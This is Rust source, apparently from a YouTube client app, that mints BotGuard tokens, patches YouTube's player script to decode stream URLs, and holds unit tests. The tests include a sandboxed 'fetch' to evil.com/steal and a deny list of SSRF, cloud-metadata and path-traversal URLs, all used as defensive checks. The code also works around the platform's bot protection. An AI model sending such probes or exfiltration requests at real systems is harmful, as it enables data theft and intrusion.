            .json(&serde_json::json!({ "content_binding": video_id }))
            .timeout(Duration::from_secs(15))
            .send()
            .await
            .ok()?;
        if !resp.status().is_success() {
            return None;
        }
        let val: Value = resp.json().await.ok()?;
        val.get("poToken")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string)
    }

    pub async fn prepare_for_video(&self, video_id: &str) -> Result<VideoContext, String> {
        let ext_pot = self.fetch_external_pot(video_id).await;
        let mut st = self.state.lock().await;
        if ext_pot.is_none() {
            self.ensure_botguard_locked(&mut st, false).await?;
        }
        let ua = st
            .user_agent
            .as_deref()
            .unwrap_or(BG_USER_AGENT_FALLBACK)
            .to_string();
        let (vd, player) = tokio::try_join!(
            self.fetch_visitor_data_if_needed(&ua, st.visitor_data.clone()),
            self.fetch_player_if_needed(&ua, st.player.clone()),
        )?;
        let visitor_data = vd.0.clone();
        let sts = player.sts;
        st.visitor_data = Some(vd);
        st.player = Some(player);
        let content_pot = match ext_pot {
            Some(p) => p,
            None => match self.mint_pot_locked(video_id).await {
                Ok(p) => p,
                Err(_) => {
                    self.ensure_botguard_locked(&mut st, true).await?;
                    self.mint_pot_locked(video_id).await?
                }
            },
        };
        let user_agent = st
            .user_agent
            .clone()
            .unwrap_or_else(|| BG_USER_AGENT_FALLBACK.to_string());
        Ok(VideoContext {
            user_agent,
            visitor_data,
            content_pot,
            sts,
        })
    }

    pub async fn deobf_batch(&self, items: &[(String, String, String)]) -> Result<Vec<String>, String> {
        if items.is_empty() {
            return Ok(Vec::new());
        }
        let items_json =
            serde_json::to_string(items).map_err(|e| format!("deobf_batch encode error: {e}"))?;
        let expr = format!(
            r#"(() => {{
  const items = {items_json};
  const fn = window._yt_player && window._yt_player.__nada_deobf;
  if (typeof fn !== "function") return {{ error: "missing __nada_deobf" }};
  try {{
    return {{ urls: items.map(([u, sp, s]) => fn(u, sp, s)) }};
  }} catch (e) {{
    return {{ error: String(e && (e.message || e)) }};
  }}
}})()"#
        );
        let mut st = self.state.lock().await;
        let mut val = self.eval_sync(&expr, Duration::from_secs(10)).await?;
        if val.get("error").and_then(Value::as_str) == Some("missing __nada_deobf") {
            st.player = None;
            let ua = st
                .user_agent
                .as_deref()
                .unwrap_or(BG_USER_AGENT_FALLBACK)
                .to_string();
            let player = self.fetch_player_if_needed(&ua, None).await?;
            st.player = Some(player);
            val = self.eval_sync(&expr, Duration::from_secs(10)).await?;
        }
        if let Some(err) = val.get("error").and_then(Value::as_str) {
            return Err(err.to_string());
        }
        let urls = val
            .get("urls")
            .and_then(Value::as_array)
            .ok_or_else(|| "deobf_batch missing urls array".to_string())?;
        let mut out = Vec::with_capacity(urls.len());
        for u in urls {
            let s = u
                .as_str()
                .ok_or_else(|| "deobf_batch non-string url".to_string())?;
            out.push(s.to_string());
        }
        if out.len() != items.len() {
            return Err("deobf_batch length mismatch".to_string());
        }
        Ok(out)
    }
}

pub fn extract_player_hash(iframe_api: &str) -> Option<String> {
    let normalized = iframe_api.replace(r"\/", "/");
    let needle = "/s/player/";
    let pos = normalized.find(needle)?;
    let rest = &normalized[pos + needle.len()..];
    let end = rest.find('/')?;
    let hash = &rest[..end];
    if (4..=64).contains(&hash.len())
        && hash
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
    {
        Some(hash.to_string())
    } else {
        None
    }
}

fn floor_char_boundary(s: &str, idx: usize) -> usize {
    let mut pos = idx.min(s.len());
    while pos > 0 && !s.is_char_boundary(pos) {
        pos -= 1;
    }
    pos
}

fn find_matching_paren(s: &str) -> Option<usize> {
    let mut depth = 1usize;
    let mut quote: Option<u8> = None;
    let mut escape = false;
    for (i, b) in s.bytes().enumerate() {
        if let Some(q) = quote {
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == q {
                quote = None;
            }
            continue;
        }
        match b {
            b'\'' | b'"' => quote = Some(b),
            b'(' => depth += 1,
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
    }
    None
}

fn split_top_level_args(args: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut paren_depth = 0usize;
    let mut bracket_depth = 0usize;
    let mut brace_depth = 0usize;
    let mut quote: Option<u8> = None;
    let mut escape = false;
    let mut start = 0usize;

    for (i, b) in args.bytes().enumerate() {
        if let Some(q) = quote {
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == q {
                quote = None;
            }
            continue;
        }
        match b {
            b'\'' | b'"' => quote = Some(b),
            b'(' => paren_depth += 1,
            b')' => paren_depth = paren_depth.saturating_sub(1),
            b'[' => bracket_depth += 1,
            b']' => bracket_depth = bracket_depth.saturating_sub(1),
            b'{' => brace_depth += 1,
            b'}' => brace_depth = brace_depth.saturating_sub(1),
            b',' if paren_depth == 0 && bracket_depth == 0 && brace_depth == 0 => {
                out.push(args[start..i].trim().to_string());
                start = i + 1;
            }
            _ => {}
        }
    }
    out.push(args[start..].trim().to_string());
    out
}

fn is_ident_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'$' || b == b'.'
}

fn extract_sig_fn(js: &str) -> Result<String, String> {
    let alr_pos = js
        .find("a.set(\"alr\",\"yes\")")
        .or_else(|| js.find("a.set('alr','yes')"))
        .or_else(|| {
            for pat in [".set(\"alr\",\"yes\")", ".set('alr','yes')"] {
                let mut start = 0;
                while let Some(rel) = js[start..].find(pat) {
                    let abs = start + rel;
                    let prefix_start = floor_char_boundary(js, abs.saturating_sub(30));
                    let prefix = &js[prefix_start..abs];
                    if !prefix.contains("||") {
                        return Some(abs);
                    }
                    start = abs + pat.len();
                }
            }
            None
        })
        .ok_or_else(|| "patch_base_js: missing .set(\"alr\",\"yes\")".to_string())?;
    let search_start = floor_char_boundary(js, alr_pos.saturating_sub(450));
    let window = &js[search_start..alr_pos];
    let fn_rel = window
        .rfind("=function(")
        .ok_or_else(|| "patch_base_js: missing =function( before alr".to_string())?;
    let fn_abs = search_start + fn_rel;
    let bytes = js.as_bytes();
    let mut start = fn_abs;
    while start > 0 && is_ident_char(bytes[start - 1]) {
        start -= 1;
    }
    let name = &js[start..fn_abs];
    if name.is_empty() {
        return Err("patch_base_js: empty sig_fn name".to_string());
    }
    Ok(name.to_string())
}

fn extract_n_call(js: &str) -> Result<String, String> {
    let get_pos = js
        .find(".get(\"alr\")||")
        .or_else(|| js.find(".get('alr')||"))
        .ok_or_else(|| "patch_base_js: missing .get(\"alr\")||".to_string())?;
    let search_start = floor_char_boundary(js, get_pos.saturating_sub(250));
    let window = &js[search_start..get_pos];

    // Prefer pattern `b=c?FN(args):fallback;`
    let mut scan = window;
    while let Some(q_pos) = scan.rfind('?') {
        let after_q = &scan[q_pos + 1..];
        if let Some(paren_open) = after_q.find('(') {
            let fn_name = after_q[..paren_open].trim();
            if !fn_name.is_empty() && fn_name.bytes().all(is_ident_char) {
                let after_open = &after_q[paren_open + 1..];
                if let Some(paren_close) = find_matching_paren(after_open) {
                    let args_str = &after_open[..paren_close];
                    let after_close = &after_open[paren_close + 1..];
                    if let Some(colon_pos) = after_close.find(':') {
                        let fallback_end = after_close[colon_pos + 1..]
                            .find(';')
                            .unwrap_or(after_close.len() - colon_pos - 1);
                        let fallback = after_close[colon_pos + 1..colon_pos + 1 + fallback_end].trim();
                        let mut parts = split_top_level_args(args_str);
                        let mut replaced_url = false;
                        for p in &mut parts {
                            if !fallback.is_empty() && p == fallback {
                                *p = "x".to_string();
                                replaced_url = true;
                            }
                        }
                        if !replaced_url {
                            if parts.len() >= 3 {
                                parts[2] = "x".to_string();
                            } else if !parts.is_empty() {
                                let last = parts.len() - 1;
                                parts[last] = "x".to_string();
                            }
                        }
                        if parts.len() >= 4 {
                            parts[3] = "false".to_string();
                        }
                        return Ok(format!("{fn_name}({})", parts.join(",")));
                    }
                }
            }
        }
        scan = &scan[..q_pos];
    }
    Err("patch_base_js: missing n-parameter call before .get(\"alr\")||".to_string())
}

pub fn extract_signature_timestamp(js: &str) -> Result<u64, String> {
    for needle in ["signatureTimestamp:", "signatureTimestamp="] {
        if let Some(pos) = js.find(needle) {
            let rest = &js[pos + needle.len()..];
            let digits: String = rest
                .trim_start()
                .chars()
                .take_while(|c| c.is_ascii_digit())
                .collect();
            if let Ok(v) = digits.parse::<u64>() {
                if v > 0 {
                    return Ok(v);
                }
            }
        }
    }
    Err("patch_base_js: missing signatureTimestamp".to_string())
}

pub fn patch_base_js(js: &str) -> Result<(String, u64), String> {
    let sig_fn = extract_sig_fn(js)?;
    let n_call = extract_n_call(js)?;
    let sts = extract_signature_timestamp(js)?;

    let (insert_at, suffix_str) = if let Some(idx) = js.rfind("})(_yt_player);") {
        (idx, "})(_yt_player);")
    } else if let Some(idx) = js.rfind("})(_yt_player)") {
        (idx, "})(_yt_player)")
    } else {
        return Err("patch_base_js: missing closing })(_yt_player)".to_string());
    };

    let hook = format!(
        ";g.__nada_deobf=function(u,sp,s){{var x={sig_fn}(u,sp||\"\",s||\"\");var r={n_call};if(typeof r===\"string\")return r;if(r&&typeof r===\"object\"){{if(typeof r.url===\"string\"&&r.url.startsWith(\"http\"))return r.url;var proto=Object.getPrototypeOf(r);if(proto){{for(var k of Object.getOwnPropertyNames(proto)){{if(k!==\"constructor\"&&typeof r[k]===\"function\"&&r[k].length===0){{try{{var v=r[k]();if(typeof v===\"string\"&&v.startsWith(\"http\"))return v;}}catch(_){{}}}}}}}}}}return String(r||x);}};"
    );

    let mut out = String::with_capacity(js.len() + hook.len() + 8);
    out.push_str(&js[..insert_at]);
    out.push_str(&hook);
    out.push_str(suffix_str);
    out.push_str(&js[insert_at + suffix_str.len()..]);
    Ok((out, sts))
}

fn read_jnn_key_from_env_file(path: &std::path::Path) -> Option<String> {
    let contents = std::fs::read_to_string(path).ok()?;
    for line in contents.lines() {
        let line = line.trim();
        if line.starts_with('#') || line.is_empty() {
            continue;
        }
        if let Some(rest) = line.strip_prefix("NADA_JNN_KEY=") {
            let val = rest.trim().trim_matches('"').trim_matches('\'');
            if !val.is_empty() {
                return Some(val.to_string());
            }
        }
    }
    None
}

fn resolve_jnn_api_key() -> Result<String, String> {
    if let Ok(val) = std::env::var("NADA_JNN_KEY") {
        let trimmed = val.trim();
        if !trimmed.is_empty() {
            return Ok(trimmed.to_string());
        }
    }
    #[cfg(not(debug_assertions))]
    {
        if let Some(val) = option_env!("NADA_JNN_KEY") {
            let trimmed = val.trim();
            if !trimmed.is_empty() {
                return Ok(trimmed.to_string());
            }
        }
        let storage_env = crate::resolve_storage_dir().join(".env");
        if let Some(val) = read_jnn_key_from_env_file(&storage_env) {
            return Ok(val);
        }
    }
    #[cfg(debug_assertions)]
    {
        for candidate in [".env", "../.env"] {
            if let Some(val) = read_jnn_key_from_env_file(std::path::Path::new(candidate)) {
                return Ok(val);
            }
        }
        if let Some(manifest_dir) = option_env!("CARGO_MANIFEST_DIR") {
            if let Some(repo_env) = std::path::Path::new(manifest_dir)
                .parent()
                .map(|p| p.join(".env"))
            {
                if let Some(val) = read_jnn_key_from_env_file(&repo_env) {
                    return Ok(val);
                }
            }
        }
        if let Some(val) = option_env!("NADA_JNN_KEY") {
            let trimmed = val.trim();
            if !trimmed.is_empty() {
                return Ok(trimmed.to_string());
            }
        }
    }
    Err("NADA_JNN_KEY is not set (configure it in .env or environment)".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn compile_time_jnn_key_uses_environment_then_repo_env() {
        let repo_env = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .parent()
            .expect("src-tauri has a parent")
            .join(".env");
        let expected = std::env::var("NADA_JNN_KEY")
            .ok()
            .map(|value| value.trim().to_string())
            .filter(|value| !value.is_empty())
            .or_else(|| read_jnn_key_from_env_file(&repo_env));
        let Some(expected) = expected else {
            return;
        };
        assert!(
            option_env!("NADA_JNN_KEY") == Some(expected.as_str()),
            "release builds must embed the configured BotGuard key"
        );
    }

    #[test]
    fn extract_player_hash_parses_iframe_api() {
        let sample = r#"var scriptUrl = 'https:\/\/www.youtube.com\/s\/player\/b485e332\/www-widgetapi.vflset\/www-widgetapi.js';"#;
        assert_eq!(extract_player_hash(sample).as_deref(), Some("b485e332"));
    }

    #[test]
    fn extract_player_hash_rejects_path_traversal_and_invalid_hashes() {
        assert_eq!(
            extract_player_hash("https://www.youtube.com/s/player/../../etc/passwd/base.js"),
            None
        );
        assert_eq!(
            extract_player_hash("https://www.youtube.com/s/player/../evil/base.js"),
            None
        );
        assert_eq!(
            extract_player_hash("https://www.youtube.com/s/player/abc/base.js"),
            None
        );
        assert_eq!(
            extract_player_hash("https://www.youtube.com/s/player/bad?x=1/base.js"),
            None
        );
        assert_eq!(
            extract_player_hash(&format!(
                "https://www.youtube.com/s/player/{}/base.js",
                "a".repeat(65)
            )),
            None
        );
        assert_eq!(
            extract_player_hash("https://www.youtube.com/s/player/ab12_cd-34/base.js").as_deref(),
            Some("ab12_cd-34")
        );
    }

    #[test]
    fn patch_base_js_extracts_sig_n_and_sts() {
        let sample = r#"
var _yt_player={};(function(g){var window=this;
var config={signatureTimestamp:20779};
$o=function(a,b,c){b=b===void 0?"":b;c=c===void 0?"":c;a=new g.Xo(a,!0);a.set("alr","yes");c&&(c=Yo(2,7910,Zo(18,237,c)),a[ca[20]](b,se(8,5744,c)));return a};
g.eO=function(a,b,c){if(a.j){b=c?Er(18,8580,a.j,b.jx):a.j;var d=new jG(b);d.get("alr")||d.set("alr","yes");}};
})(_yt_player);
"#;
        let (patched, sts) = patch_base_js(sample).unwrap();
        assert_eq!(sts, 20779);
        assert!(patched.contains("g.__nada_deobf=function(u,sp,s)"));
        assert!(patched.contains("var x=$o(u,sp||\"\",s||\"\");"));
        assert!(patched.contains("var r=Er(18,8580,x,false);"));
        assert!(patched.ends_with("})(_yt_player);\n"));
    }

    #[test]
    fn patch_base_js_handles_3_arg_n_and_single_quotes() {
        let sample = r#"
var _yt_player={};(function(g){
var x={signatureTimestamp=20801};
g.ab=function(p,q,r){p=new g.Xo(p,!0);p.set('alr','yes');return p};
if(m.url){b=c?Nf(7,m.url):m.url;var d=new jG(b);d.get('alr')||d.set('alr','yes');}
})(_yt_player)
"#;
        let (patched, sts) = patch_base_js(sample).unwrap();
        assert_eq!(sts, 20801);
        assert!(patched.contains("var x=g.ab(u,sp||\"\",s||\"\");"));
        assert!(patched.contains("var r=Nf(7,x);"));
    }

    #[test]
    fn patch_base_js_handles_utf8_boundaries_and_nested_parens() {
        let pad_428 = "a".repeat(428);
        let pad_185 = "b".repeat(185);
        // Place multi-byte UTF-8 chars right across the 450-byte / 250-byte slice edges
        let sample = format!(
            "var _yt_player={{}};(function(g){{\n\
            var signatureTimestamp=20999;\n\
            var u='🎵';$x=function(a,b,c){{{pad_428}a.set(\"alr\",\"yes\");return a}};\n\
            var m='🎵';{pad_185}if(a.j){{b=c?Er(18,helper(1,2),a.j,b.jx):a.j;var d=new jG(b);d.get(\"alr\")||d.set(\"alr\",\"yes\");}}\n\
            }})(_yt_player);"
        );
        let (patched, sts) = patch_base_js(&sample).unwrap();
        assert_eq!(sts, 20999);
        assert!(patched.contains("var x=$x(u,sp||\"\",s||\"\");"));
        assert!(patched.contains("var r=Er(18,helper(1,2),x,false);"));
    }

    #[test]
    fn send_with_transient_retry_recovers_after_connection_drop() {
        use std::io::{Read, Write};
        use std::net::TcpListener;
        use std::sync::atomic::AtomicUsize;

        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let hits = Arc::new(AtomicUsize::new(0));
        let hits_bg = hits.clone();

        std::thread::spawn(move || {
            for stream in listener.incoming().take(3) {
                let Ok(mut s) = stream else { break };
                let n = hits_bg.fetch_add(1, Ordering::SeqCst);
                let mut buf = [0u8; 1024];
                let _ = s.read(&mut buf);
                if n < 2 {
                    // Drop connection without sending HTTP response (transient error)
                    drop(s);
                } else {
                    let _ = s.write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                    );
                }
            }
        });

        let rt = tokio::runtime::Runtime::new().unwrap();
        let client = reqwest::Client::builder()
            .connect_timeout(Duration::from_secs(2))
            .build()
            .unwrap();
        let url = format!("http://127.0.0.1:{port}/test");
        let resp = rt
            .block_on(send_with_transient_retry(|| client.get(&url)))
            .unwrap();
        assert_eq!(resp.status(), reqwest::StatusCode::OK);
        assert_eq!(hits.load(Ordering::SeqCst), 3);
    }

    #[test]
    fn callback_bridge_roundtrip() {
        let bridge = CallbackBridge::start().unwrap();
        let (_id, url, rx) = bridge.register();
        let client = reqwest::blocking::Client::new();

        let preflight = client
            .request(reqwest::Method::OPTIONS, &url)
            .send()
            .unwrap();
        assert_eq!(preflight.status(), reqwest::StatusCode::OK);
        assert_eq!(
            preflight
                .headers()
                .get("Access-Control-Allow-Origin")
                .and_then(|v| v.to_str().ok()),
            Some("https://www.youtube.com")
        );
        let allow_headers = preflight
            .headers()
            .get("Access-Control-Allow-Headers")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("");
        assert!(allow_headers.to_ascii_lowercase().contains("x-nada-cb-token"));

        let resp = client
            .post(&url)
            .header("X-Nada-Cb-Token", bridge.token())
            .body(r#"{"ok":true,"value":{"pot":"abc123"}}"#)
            .send()
            .unwrap();
        assert_eq!(resp.status(), reqwest::StatusCode::OK);
        assert_eq!(
            resp.headers()
                .get("Access-Control-Allow-Origin")
                .and_then(|v| v.to_str().ok()),
            Some("https://www.youtube.com")
        );
        let raw = rx.recv_timeout(Duration::from_secs(2)).unwrap();
        let val = unwrap_callback_payload(&raw).unwrap();
        assert_eq!(val["pot"], "abc123");
    }

    #[test]
    fn quickjs_host_eval_async_sends_callback_token_and_blocks_untrusted_fetch() {
        let host = QuickJsHost::start().unwrap();
        let val = host
            .eval_async_json("return { ok_qjs: 42 };", Duration::from_secs(5))
            .unwrap();
        assert_eq!(val["ok_qjs"], 42);

        let err = host
            .eval_async_json(
                "await fetch('https://evil.com/steal'); return true;",
                Duration::from_secs(5),
            )
            .unwrap_err();
        assert!(err.contains("blocked fetch URL"), "unexpected err: {err}");
    }

    #[test]
    fn callback_bridge_rejects_missing_or_invalid_token() {
        let bridge = CallbackBridge::start().unwrap();
        let (_id, url, rx) = bridge.register();
        let client = reqwest::blocking::Client::new();

        let missing = client
            .post(&url)
            .body(r#"{"ok":true,"value":{"pot":"hijacked"}}"#)
            .send()
            .unwrap();
        assert_eq!(missing.status(), reqwest::StatusCode::FORBIDDEN);

        let wrong = client
            .post(&url)
            .header("X-Nada-Cb-Token", "invalid-token")
            .body(r#"{"ok":true,"value":{"pot":"hijacked"}}"#)
            .send()
            .unwrap();
        assert_eq!(wrong.status(), reqwest::StatusCode::FORBIDDEN);
        assert!(rx.try_recv().is_err());

        let ok = client
            .post(&url)
            .header("X-Nada-Cb-Token", bridge.token())
            .body(r#"{"ok":true,"value":{"pot":"valid"}}"#)
            .send()
            .unwrap();
        assert_eq!(ok.status(), reqwest::StatusCode::OK);
        let raw = rx.recv_timeout(Duration::from_secs(2)).unwrap();
        let val = unwrap_callback_payload(&raw).unwrap();
        assert_eq!(val["pot"], "valid");
    }

    #[test]
    fn quickjs_host_interrupts_infinite_loop() {
        let host = QuickJsHost::start().unwrap();
        let sync_err = host
            .eval_sync_json("(() => { while (true) {} })()", Duration::from_millis(120))
            .unwrap_err();
        assert!(
            sync_err.contains("QuickJS sync eval error"),
            "unexpected sync err: {sync_err}"
        );

        let async_err = host
            .eval_async_json("while (true) {} return 1;", Duration::from_millis(120))
            .unwrap_err();
        assert!(
            async_err.contains("QuickJS async eval error")
                || async_err.contains("timed out"),
            "unexpected async err: {async_err}"
        );

        // Runtime remains usable for subsequent evaluations after interrupt
        let ok = host
            .eval_sync_json("1 + 2", Duration::from_secs(2))
            .unwrap();
        assert_eq!(ok, 3);
    }

    #[test]
    fn execute_native_fetch_allows_only_bridge_and_google_https_hosts() {
        let client = reqwest::blocking::Client::new();
        let bridge_port = 12345u16;
        for bad in [
            "https://evil.com/steal",
            "http://www.youtube.com/api/jnn/v1/Create",
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:8080@evil.com/_bg/1",
            "http://127.0.0.1/_bg/1",
            "http://127.0.0.1:9999/_bg/1",
            "http://127.0.0.1:12345/other",
            "https://127.0.0.1:12345/_bg/1",
            "https://notyoutube.com/api",
            "https://youtube.com.evil.com/api",
            "file:///C:/Windows/win.ini",
        ] {
            let req = serde_json::json!({ "url": bad, "method": "GET" }).to_string();
            let resp: Value =
                serde_json::from_str(&execute_native_fetch(&client, bridge_port, req)).unwrap();
            assert_eq!(resp["ok_transport"], false, "expected block for {bad}");
        }

        for good in [
            "http://127.0.0.1:12345/_bg/1",
            "https://www.youtube.com/api/jnn/v1/Create",
            "https://rr1---sn-4g5e6nzz.googlevideo.com/videoplayback",
            "https://www.gstatic.com/bg/interp.js",
            "https://accounts.google.com/",
        ] {
            assert!(
                is_allowed_native_fetch_url(good, bridge_port),
                "expected allow for {good}"
            );
        }
    }

    #[test]
    fn callback_bridge_rejects_oversized_body_with_413() {
        let bridge = CallbackBridge::start().unwrap();
        assert_eq!(bridge.token().len(), 64);
        let (_id, url, rx) = bridge.register();
        let client = reqwest::blocking::Client::new();

        let oversized = vec![b'a'; (MAX_CALLBACK_BODY_BYTES as usize) + 1];
        let resp = client
            .post(&url)
            .header("X-Nada-Cb-Token", bridge.token())
            .body(oversized)
            .send()
            .unwrap();
        assert_eq!(resp.status(), reqwest::StatusCode::PAYLOAD_TOO_LARGE);
        assert!(rx.try_recv().is_err());

        // Also verify streaming/chunked body exceeding limit without Content-Length returns 413
        let oversized_stream = vec![b'b'; (MAX_CALLBACK_BODY_BYTES as usize) + 128];
        let resp_chunked = client
            .post(&url)
            .header("X-Nada-Cb-Token", bridge.token())
            .body(reqwest::blocking::Body::new(std::io::Cursor::new(
                oversized_stream,
            )))
            .send()
            .unwrap();
        assert_eq!(resp_chunked.status(), reqwest::StatusCode::PAYLOAD_TOO_LARGE);
        assert!(rx.try_recv().is_err());
    }

    #[test]
    fn quickjs_crypto_get_random_values_fills_uint8_array() {
        let host = QuickJsHost::start().unwrap();
        let val = host
            .eval_sync_json(
                r#"(() => {
                    const a = new Uint8Array(32);
                    const ret = crypto.getRandomValues(a);
                    const b = new Uint8Array(32);
                    crypto.getRandomValues(b);
                    let anyNonZero = false;
                    let differs = false;
                    for (let i = 0; i < 32; i++) {
                        if (a[i] !== 0) anyNonZero = true;
                        if (a[i] !== b[i]) differs = true;
                    }
                    let threw = false;
                    try { crypto.getRandomValues(new Uint8Array(65537)); } catch (_) { threw = true; }
                    return { sameRef: ret === a, len: a.length, anyNonZero, differs, threw };
                })()"#,
                Duration::from_secs(5),
            )
            .unwrap();
        assert_eq!(val["sameRef"], true);
        assert_eq!(val["len"], 32);
        assert_eq!(val["anyNonZero"], true);
        assert_eq!(val["differs"], true);
        assert_eq!(val["threw"], true);
    }

    #[test]
    fn disk_player_cache_roundtrip_and_validation() {
        let dir = std::env::temp_dir().join(format!("nada-pcache-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let cache = DiskPlayerCache {
            hash: "b485e332".to_string(),
            sts: 20779,
            patched_js: "var _yt_player={};".to_string(),
        };
        save_disk_player_cache(&dir, &cache);
        let loaded = load_disk_player_cache(&dir).expect("cache should load");
        assert_eq!(loaded.hash, "b485e332");
        assert_eq!(loaded.sts, 20779);
        assert_eq!(loaded.patched_js, "var _yt_player={};");

        // Invalid hash rejected
        std::fs::write(
            dir.join("player_cache.json"),
            r#"{"hash":"../bad","sts":20779,"patched_js":"x"}"#,
        )
        .unwrap();
        assert!(load_disk_player_cache(&dir).is_none());

        let _ = std::fs::remove_dir_all(&dir);
    }
}
